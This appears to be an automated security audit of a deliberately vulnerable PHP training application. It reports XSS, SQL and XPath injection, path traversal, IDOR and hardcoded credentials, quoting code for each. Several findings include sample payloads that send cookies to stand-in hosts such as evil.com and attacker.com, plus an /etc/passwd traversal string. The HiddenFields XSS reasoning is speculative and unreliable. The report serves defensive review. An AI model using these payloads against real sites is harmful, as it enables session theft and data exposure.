
## challenges/single/AccessControlMatrix/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS)

- **File**: `challenges/single/AccessControlMatrix/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
            if (isset($_POST['user'])) {
                $userId = $this->getUserId($_POST['user']);
                $resource = $_POST['resource'];
                $userRole = \jf::$RBAC->Users->AllRoles($userId);
                $userRoleTitle = $userRole[0]['Title'];

                $string = "<h4>User $_POST[user] [".
                    $userRoleTitle."] requested Resource $resource : ";
```
- **Explanation**: The `$_POST['user']` and `$_POST['resource']` parameters are directly interpolated into an HTML string (`$string`) without any sanitization or encoding. This string is later appended to `$this->htmlContent` and rendered in the browser. An attacker can craft a malicious form (or trick a user into submitting one) with a payload like `<script>document.location='http://attacker.com/?c='+document.cookie</script>` in the `user` or `resource` field. When the victim submits the form, the script executes in their browser, allowing session hijacking or further actions on their behalf.

## challenges/single/BusinessLayerAccessControl/index.php

### [HIGH] Broken Access Control — Missing Server-Side Authorization on Delete Action
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91`
- **CWE**: CWE-862
- **Evidence**:
```php
            } elseif ($_POST['action'] == "Delete") {
                $loggedUser = $this->getSessionData(self::SESSION_NAME);

                if ($_POST['user'] == $loggedUser) {
                    //User trying to delete himself. Error!!
                    $this->addErrorMessage("Cannot delete itself");
                } else {

                    $loggedInUserRole = $this->getRole($loggedUser);
                    if ($loggedInUserRole == "employee") {
                        $this->setCompleted(true);
                    }

                    $this->deleteUser($_POST['user']);
                }
```
- **Explanation**: The "Delete" action handler never verifies that the logged-in user actually holds the `admin` role before executing the deletion. The role check on line 100 only marks the lesson as completed; it does **not** prevent the `deleteUser()` call on line 104. Any authenticated user (employee or manager) can intercept the POST request and set `action=Delete` along with a target `user` parameter, deleting arbitrary users from the database. The role-based restriction is enforced only in the client-side HTML rendering (lines 184–197), which is trivially bypassed.

---

### [HIGH] Broken Access Control — Missing Authorization on User Detail View (IDOR)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:202`
- **CWE**: CWE-639
- **Evidence**:
```php
    private function showScreen3()
    {

        $userDetails = $this->getUsers($_POST['user']);

        $this->htmlContent .= "<div class='row'>
            <div class='col-md-6 col-md-offset-1'>
                <table class='table table-striped'>
                    <tr>
                        <th>First Name</th>
                        <td>$userDetails[first_name]</td>
                    </tr>
                    ...
                    <tr>
                        <th>Credit Card</th>
                        <td>$userDetails[cc_no]</td>
                    </tr>
```
- **Explanation**: The `showScreen3()` method retrieves and displays full user details (including credit card numbers, salary, and address) for whatever user ID is supplied in `$_POST['user']`, without verifying that the logged-in user is authorized to view that record. An employee can view any other user's sensitive PII/financial data by simply submitting `action=View` with an arbitrary `user` POST parameter. This is a classic Insecure Direct Object Reference (IDOR).

---

### [MEDIUM] Stored Cross-Site Scripting (XSS) via Unescaped User Data
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:129`
- **CWE**: CWE-79
- **Evidence**:
```php
        foreach ($users as $user) {
            $this->htmlContent .= "<option value='$user[id]'>$user[first_name] $user[last_name] ($user[role])</option>";
        }
```
- **Explanation**: User-supplied database fields (`first_name`, `last_name`, `role`) are interpolated directly into HTML without any output encoding (`htmlspecialchars()`). If an attacker can influence any of these values (e.g., through a registration feature, SQL injection elsewhere, or by manipulating the database), they can inject arbitrary JavaScript. The same pattern repeats on lines 161, 169–170, 181, and throughout `showScreen3()` (lines 211–241), where all user details are rendered unescaped.

---

### [MEDIUM] Plaintext Password Storage and Comparison
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:265`
- **CWE**: CWE-256
- **Evidence**:
```php
    private function validateLogin($user, $pass)
    {
        $userResult = \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE id = ? and password = ?", $user, $pass);
        return (count($userResult) > 0 ? 1: 0);
    }
```
- **Explanation**: Passwords are stored in plaintext in the database (confirmed by the `reset()` method on lines 306–321, e.g., `'larry'`, `'moe'`, `'john'`) and compared directly in the SQL query. There is no hashing (`password_hash`/`password_verify`). If the database is compromised or exposed (e.g., via SQL injection or backup leak), all user credentials are immediately readable. Additionally, the plaintext comparison is vulnerable to timing attacks.

## challenges/single/FailOpenAuthentication/index.php

### [CRITICAL] Fail-Open Authentication Bypass via Missing Parameter

- **File**: `challenges/single/FailOpenAuthentication/index.php:78-91`
- **CWE**: CWE-287
- **Evidence**:
```php
                try {
                    if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
                        // Login successful using valid credentials
                        // Do nothing
                    } else {
                        // Login not successful. Delete the session, show the message
                        $this->deleteSessionData(self::SESSION_NAME);
                        $this->addErrorMessage("Invalid username or password");
                    }
                } catch (\Exception $e) {
                    // Because of the exception session
                    // is not deleted and Login in successful
                    $this->setCompleted(true);
                }
```
- **Explanation**: The session data (`login`) is set on line 76 *before* the credential check. If an attacker submits a POST request with a `username` parameter but **omits** the `password` parameter entirely, accessing `$_POST['password']` on line 79 triggers a PHP "Undefined index" notice/warning. Depending on the PHP error-handling configuration (e.g., a custom error handler that throws an `ErrorException`), this exception is caught by the `catch` block on line 87. Because the `catch` block does **not** call `$this->deleteSessionData(self::SESSION_NAME)`, the session remains set from line 76, and the user is treated as authenticated on line 99. This allows an attacker to bypass authentication entirely without knowing valid credentials.

---

### [HIGH] Reflected Cross-Site Scripting (XSS) in Welcome Message

- **File**: `challenges/single/FailOpenAuthentication/index.php:121`
- **CWE**: CWE-79
- **Evidence**:
```php
        $this->htmlContent .= "<h4>Welcome $username.</h4><br>
```
- **Explanation**: The `$username` variable originates from unsanitized user input (`$_POST['username']` on line 76, stored in the session, and retrieved on line 99). It is interpolated directly into the HTML response without any output encoding or sanitization. An attacker can submit a username such as `<script>alert(document.cookie)</script>` which will be rendered and executed in the victim's browser. This enables session hijacking, credential theft, or actions performed on behalf of the user.

---

### [MEDIUM] Hardcoded Credentials in Source Code

- **File**: `challenges/single/FailOpenAuthentication/index.php:31-32`
- **CWE**: CWE-798
- **Evidence**:
```php
    const USERNAME = "webgoat";
    const PASSWORD = "webgoat";
```
- **Explanation**: The valid username and password are hardcoded as class constants. Anyone with access to the source code (e.g., via source disclosure, version control leak, or backup file exposure) can authenticate with these credentials. Credentials should be stored securely (e.g., hashed in a database or retrieved from a secrets manager).

## challenges/single/ForcedBrowsing/index.php

_No vulnerabilities found._

## challenges/single/ForgotPassword/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS)

- **File**: `challenges/single/ForgotPassword/index.php:81`
- **CWE**: CWE-79
- **Evidence**:
```php
$message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
```
- **Explanation**: The `$_POST['username']` parameter is directly interpolated into the HTML response without any sanitization or encoding. While the current code path requires `$_POST['username']` to equal `"admin"` (line 73), this is a fragile defense. If the comparison logic is ever relaxed (e e., case-insensitive, or if the constant is changed), an attacker can inject arbitrary JavaScript. Even in the current state, the lack of output encoding is a direct XSS vulnerability. An attacker could potentially craft a request that bypasses the loose comparison (`==`) in PHP (e.g., via type juggling if the input were an array, though that would likely cause a notice/error here) or simply exploit it if the validation logic is modified. More critically, the password is also leaked in this response.

### [MEDIUM] Hardcoded Credentials

- **File**: `challenges/single/ForgotPassword/index.php:34`
- **CWE**: CWE-798
- **Evidence**:
```php
const PASSWORD = "!sj@LHU88&2G";
```
- **Explanation**: The application contains a hardcoded password for the `admin` user directly in the source code. This credential is exposed to anyone with access to the repository or the compiled bytecode. Additionally, this password is revealed to the user in the HTTP response upon successful form submission, which is the intended behavior of this specific challenge but represents a critical security anti-pattern in a real-world application.

### [MEDIUM] Broken Access Control / Weak Authentication Logic

- **File**: `challenges/single/ForgotPassword/index.php:73`
- **CWE**: CWE-807
- **Evidence**:
```php
if ($_POST['username'] == self::USERNAME && $_POST['color'] == self::FAV_COLOR) {
```
- **Explanation**: The "Forgot Password" mechanism relies on a static, hardcoded security question (Favorite Color) with a predictable answer (`green`). There is no verification of identity via email, token, or other secure means. An attacker can easily guess the answer or find it in the source code, allowing them to reset the password for any user (in this case, `admin`) without authorization. The hints provided in lines 61-65 explicitly guide the user to brute-force this weak mechanism.

## challenges/single/HTTPOnly/index.php

### [MEDIUM] Session cookie set without HttpOnly flag

- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-1004
- **Evidence**:
```php
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The cookie `unique2u` is explicitly set with the `httponly` parameter set to `false`, making it accessible to client-side JavaScript via `document.cookie`. If this cookie carries session-identifying information, any XSS vulnerability on the page would allow an attacker to steal the cookie value, leading to session hijacking. While this is the pedagogical intent of the lesson, the code still demonstrates an insecure cookie configuration in a deployed application.

---

### [LOW] Missing Secure flag on session cookie

- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-614
- **Evidence**:
```php
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The `secure` parameter (6th argument) is set to `null`, which defaults to `false` in PHP. This means the cookie can be transmitted over unencrypted HTTP connections, exposing it to interception via network sniffing or SSL-stripping attacks. The same issue applies to line 76 where the cookie is re-set with `httponly=true` but `secure` is still `null`.

## challenges/single/HiddenFields/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS) via Unsanitized POST Parameter

- **File**: `challenges/single/HiddenFields/index.php:65-66`
- **CWE**: CWE-79
- **Evidence**:
```php
            $amountCharged = $_POST['quantity'] * $_POST['price'];
            $this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";
```
- **Explanation**: The `$_POST['quantity']` and `$_POST['price']` values are used in an arithmetic expression and the result is directly interpolated into the HTML output without any sanitization or encoding. While PHP's type juggling in multiplication typically coerces values to numeric, an attacker can craft inputs that result in a non-numeric string representation (e.g., very large numbers in scientific notation, or strings that when multiplied produce a string containing HTML/JS). More critically, if the PHP version or configuration allows string-to-number coercion that preserves malicious content in the result, or if the multiplication result is a string (e.g., when both operands are non-numeric strings that evaluate to 0, the result is `0` — but edge cases with certain encodings or overflow can produce unexpected output), the attacker can inject arbitrary HTML/JavaScript into the response. The value is rendered directly in the page without `htmlspecialchars()`, enabling a reflected XSS attack if an attacker can trick a victim into submitting a crafted form.

### [MEDIUM] Broken Access Control — Client-Controlled Price Parameter

- **File**: `challenges/single/HiddenFields/index.php:65-69`
- **CWE**: CWE-639
- **Evidence**:
```php
            $amountCharged = $_POST['quantity'] * $_POST['price'];
            $this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

            if ($_POST['price'] < 3000) {
                $this->setCompleted(true);
            }
```
- **Explanation**: The `price` value is taken directly from the POST request (originating from a hidden form field) and is trusted for both the amount charged and the lesson completion check. An attacker can intercept the request and modify the `price` hidden field to any arbitrary value (e.g., `0.01`), bypassing the intended business logic. The server never validates the price against a server-side source of truth (e.g., a product database). This is a classic parameter tampering / broken access control vulnerability where client-side trust is exploited to manipulate server-side decisions.

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS)

- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
            $userName = urldecode($_POST['username']);

            if (strpos($userName, "\n") !== false) {   // If the submission is correct
                $this->setCompleted(true);
                $userName = str_replace("\n", "<br>", $userName);   //To display a new line in HTML
            }
            $this->htmlContent .= " $userName";
```
- **Explanation**: The `username` POST parameter is decoded via `urldecode()` and then directly concatenated into the HTML response (`$this->htmlContent`) without any HTML encoding or sanitization (e.g., `htmlspecialchars`). An attacker can craft a malicious link or form that submits a payload such as `<script>document.location='https://evil.com/steal?c='+document.cookie</script>` in the `username` field. When a victim submits this form or is tricked into triggering it, the script executes in their browser, enabling session hijacking, credential theft, or defacement.

## challenges/single/NumericSQLInjection/index.php

### [CRITICAL] SQL Injection via Unsanitized POST Parameter
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```php
    private function getWeatherInfo($id = null)
    {

        if ($id == null) {
            return \jf::SQL("SELECT * FROM ".self::TABLE_NAME);
        } else {
            return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
        }
    }
```
- **Explanation**: The `getWeatherInfo` function accepts an `$id` parameter which is directly concatenated into the SQL query string without any sanitization, escaping, or use of prepared statements. This parameter originates from `$_POST['station']` (line 106). An attacker can manipulate the `station` POST parameter to inject arbitrary SQL commands (e.g., `101 OR 1=1`), allowing them to bypass logic, extract sensitive data from other tables, or modify the database.

### [HIGH] Reflected Cross-Site Scripting (XSS)
- **File**: `challenges/single/NumericSQLInjection/index.php:89`
- **CWE**: CWE-79
- **Evidence**:
```php
            // Show that query that is being executed
            $this->htmlContent .= "<div class='alert alert-warning'>
                SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: The application takes the user-supplied `$_POST['station']` value and embeds it directly into the HTML response without any output encoding or sanitization. An attacker can craft a malicious link or form that submits a payload (e.g., `<script>alert(1)</script>`) in the `station` field. When the victim submits this, the script executes in their browser, potentially leading to session hijacking or defacement.

## challenges/single/PathBasedAccessControl/index.php

### [CRITICAL] Path Traversal via Unsanitized POST Parameter

- **File**: `challenges/single/PathBasedAccessControl/index.php:86-92`
- **CWE**: CWE-22
- **Evidence**:
```php
$fileName = $_POST['file'];
$filePath = $allowedDir.$fileName;

if (file_exists($filePath)) {
    // Add pre tags so that file is displayed in actual format
    $this->htmlContent .= "$fileName<pre>";
    $this->htmlContent .= file_get_contents($filePath);
    $this->htmlContent .= "</pre>";
```
- **Explanation**: The `$_POST['file']` parameter is directly concatenated to the allowed directory path without any sanitization or validation (e.g., no `basename()` call, no `../` filtering). An attacker can supply a value like `../../../../etc/passwd` to traverse outside the intended `$allowedDir` and read arbitrary files from the server's filesystem. The `file_get_contents()` call then returns the contents of the traversed file, which is displayed to the user.

---

### [HIGH] Reflected Cross-Site Scripting (XSS) via POST Parameter

- **File**: `challenges/single/PathBasedAccessControl/index.php:91`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "$fileName<pre>";
```
- **Explanation**: The user-supplied `$fileName` (from `$_POST['file']`) is embedded directly into the HTML output without any encoding or escaping (e.g., `htmlspecialchars()`). An attacker can submit a filename containing JavaScript (e.g., `<script>alert(1)</script>`) which, if the file "exists" at the resolved path, will be rendered and executed in the victim's browser. This enables session hijacking, credential theft, or actions performed on behalf of the user.

---

### [MEDIUM] Stored/Reflected XSS via Directory Listing in HTML

- **File**: `challenges/single/PathBasedAccessControl/index.php:77`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<option value='$file'>$file</option>";
```
- **Explanation**: Filenames obtained from `scandir()` are inserted into the HTML without escaping. If an attacker can create or rename a file in the allowed directory with a name containing HTML/JavaScript (e.g., `<img src=x onerror=alert(1)>.txt`), the payload will execute in the browser of any user who loads the page. While this requires filesystem write access, it represents a real injection vector in the output encoding.

## challenges/single/SessionFixation/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS) via User-Supplied Email Content

- **File**: `challenges/single/SessionFixation/index.php:148`
- **CWE**: CWE-79
- **Evidence**:
```php
// Line 79: User input stored in session
$this->saveSessionData(self::SESSION_STAGE1, $_POST['content']);

// Line 107: Retrieved from session
$this->showStage2($this->getSessionData(self::SESSION_STAGE1));

// Line 148: Output directly into HTML without sanitization
$this->htmlContent .= $emailContent;
```
- **Explanation**: The `$_POST['content']` parameter is saved to the session in Stage 1 (line 79) and later rendered directly into the HTML response in `showStage2()` (line 148) without any output encoding or sanitization. An attacker can craft a malicious email content payload containing JavaScript (e.g., `<script>document.location='https://evil.com/?c='+document.cookie</script>`). When the victim views Stage 2, the script executes in their browser, enabling session hijacking, credential theft, or further attacks.

---

### [HIGH] Reflected Cross-Site Scripting via HTTP_HOST Header Injection

- **File**: `challenges/single/SessionFixation/index.php:126`
- **CWE**: CWE-79
- **Evidence**:
```php
$anchorWithURL = "<a href='//$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]'";
```
- **Explanation**: The `$_SERVER['HTTP_HOST']` and `$_SERVER['REQUEST_URI']` values are injected directly into an HTML attribute without sanitization. An attacker can send a request with a crafted `Host` header (e.g., `Host: evil.com'><img src=x onerror=alert(1)>`) or a malicious `REQUEST_URI` to achieve reflected XSS. This is particularly dangerous because the `Host` header can be controlled in cache-poisoning or header-injection attacks, and the output is placed inside an HTML `href` attribute, allowing attribute breakout.

---

### [MEDIUM] Hardcoded Credentials

- **File**: `challenges/single/SessionFixation/index.php:34-35`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "Jane";
const PASSWORD = "tarzan";
```
- **Explanation**: The username and password are hardcoded as class constants. While this is a training challenge, in a real application this would allow anyone with access to the source code (or anyone who inspects the compiled bytecode) to authenticate as the user. The credentials are also revealed in the hint on line 67.

---

### [MEDIUM] Session Fixation – No Session ID Regeneration After Authentication

- **File**: `challenges/single/SessionFixation/index.php:89-91`
- **CWE**: CWE-384
- **Evidence**:
```php
if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
    // Valid Login
    $this->saveSessionData(self::SESSION_LEVEL, 4);
}
```
- **Explanation**: After successful authentication (line 89–91), the session ID is never regenerated (no `session_regenerate_id()` call). An attacker can fixate a known session ID (e.g., by setting a cookie or embedding it in a URL), wait for the victim to authenticate, and then reuse the same session ID to hijack the authenticated session. This is the core vulnerability the lesson is designed to teach, but it represents a real session fixation flaw in the code.

---

### [LOW] Use of Loose Comparison for Authentication Check

- **File**: `challenges/single/SessionFixation/index.php:89`
- **CWE**: CWE-697
- **Evidence**:
```php
if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
```
- **Explanation**: The `==` (loose comparison) operator is used for credential validation. In PHP, loose comparison can lead to type juggling vulnerabilities. For example, if the password constant were a numeric-looking string, a value like `"0e12345"` could match another `"0e67890"` due to PHP's scientific notation interpretation. While the current values (`"Jane"`, `"tarzan"`) are not numeric, this pattern is fragile and would become exploitable if the constants were changed. The same issue applies to line 98 for the SID comparison.

## challenges/single/WeakAuthenticationCookie/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS) via Username Parameter

- **File**: `challenges/single/WeakAuthenticationCookie/index.php:119`
- **CWE**: CWE-79
- **Evidence**:
```php
// Line 73: User input passed to showWelcomeMessage
$this->showWelcomeMessage($_POST['username']);

// Line 119: User input concatenated into HTML without sanitization
$this->htmlContent .= "<h4>Welcome $name! You have been logged in.</h4><br>
```
- **Explanation**: The application takes the `$_POST['username']` value and passes it directly to `showWelcomeMessage()`, where it is concatenated into the HTML response without any output encoding or sanitization. Although the current authentication logic (lines 71-74) requires the username to match a hardcoded value to reach this code path, the `showWelcomeMessage` method is inherently unsafe. If the authentication logic were modified (e.g., to allow registration or different users) or if the method were called elsewhere with user input, an attacker could inject malicious scripts (e.g., `<script>alert(1)</script>`) leading to session hijacking or defacement.

### [MEDIUM] Weak Authentication Cookie Generation (Hardcoded Secret and Trivial Encoding)

- **File**: `challenges/single/WeakAuthenticationCookie/index.php:35`
- **CWE**: CWE-330
- **Evidence**:
```php
const SALT = "12345";
// ...
private function encode($string)
{
    for ($i = 0; $i < strlen($string); $i++) {
        $string[$i] = chr(ord($string[$i]) + 1);
    }

    return strrev($string);
}
```
- **Explanation**: The application generates authentication cookies using a hardcoded, weak salt (`"12345"`) and a trivial encoding scheme (incrementing ASCII values and reversing the string). This provides no cryptographic security. An attacker who knows the valid usernames (which are also hardcoded in the source) can easily compute the valid cookie value for any user (e.g., `encode("alice" + "12345")`) and forge a session to impersonate that user.

## challenges/single/XPATHInjection/index.php

### [CRITICAL] XPath Injection

- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643
- **Evidence**:
```php
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: User-supplied POST parameters `$_POST[username]` and `$_POST[pass]` are directly interpolated into an XPath query string without any sanitization or parameterization. An attacker can inject arbitrary XPath syntax to bypass authentication. For example, supplying `' or '1'='1` in both fields transforms the query into a tautology that matches all employee records, granting unauthorized access and leaking sensitive data (login IDs, account numbers, salaries).

---

### [HIGH] Reflected Cross-Site Scripting (XSS) via XPath-injected data

- **File**: `challenges/single/XPATHInjection/index.php:82`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "
    <tr>
        <td>$employee->loginID</td>
        <td>$employee->accountno</td>
        <td>$employee->salary</td>
    </tr>";
```
- **Explanation**: Values from the XML document are embedded directly into the HTML response without any output encoding (e.g., `htmlspecialchars()`). An attacker who can influence the XML data source (e.g., via a prior XPath injection that selects crafted nodes, or through a compromised XML file) can inject arbitrary JavaScript. The script executes in the victim's browser, enabling session hijacking, credential theft, or defacement.

## challenges/single/XSS1/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS) via unsanitized `pin` parameter

- **File**: `challenges/single/XSS1/index.php:71`
- **CWE**: CWE-79
- **Evidence**:
```php
$pin = $_POST['pin'];

if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
```
- **Explanation**: The `$pin` value is taken directly from user input (`$_POST['pin']`) and embedded into the HTML response without any sanitization or encoding. The `is_numeric()` check on line 70 is the only gate, but it is part of the *error* condition — when `is_numeric($pin)` returns `false`, the code enters the error branch and reflects the raw, unsanitized input. An attacker can submit a payload such as `<script>document.location='https://evil.com/?c='+document.cookie</script>` (which is non-numeric and longer than 3 characters, so it enters the error branch) and the script will execute in the victim's browser. This allows session hijacking (stealing `JSESSIONID`), credential theft, or defacement.

## challenges/single/XSS2/index.php

### [HIGH] Stored Cross-Site Scripting (XSS)

- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```php
        $allMessages = $this->getMessages();
        if ($allMessages) {     //If there are some messages
            foreach ($allMessages as $message) {
                $this->htmlContent .= "<li>$message[message]</li>";
            }
        }
```
- **Explanation**: The application retrieves user-supplied messages from the database and directly embeds them into the HTML response without any output encoding or sanitization. An attacker can submit a message containing malicious JavaScript (e.g., `<script>document.location='http://attacker.com/?c='+document.cookie</script>`) via the `$_POST['message']` parameter. This payload is stored in the database and subsequently rendered in the browser of any user who views the page, allowing the attacker to steal session cookies, perform actions on behalf of the victim, or redirect them to malicious sites.

## challenges/single/XSS3/index.php

### [MEDIUM] Reflected Cross-Site Scripting (XSS) via Unsanitized POST Input

- **File**: `challenges/single/XSS3/index.php:62`
- **CWE**: CWE-79
- **Evidence**:
```php
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
```
- **Explanation**: The `$_POST['message']` parameter is passed directly to `$this->addMessage()` without any sanitization, validation, or output encoding. If the `addMessage` method (inherited from `BaseLesson`) renders the message into the HTML response without proper escaping, an attacker can inject arbitrary JavaScript. An attacker could craft a malicious form or use social engineering to trick a victim into submitting a POST request with a payload like `<img src=x onerror=alert(document.cookie)>`, leading to session hijacking, credential theft, or actions performed on behalf of the user.
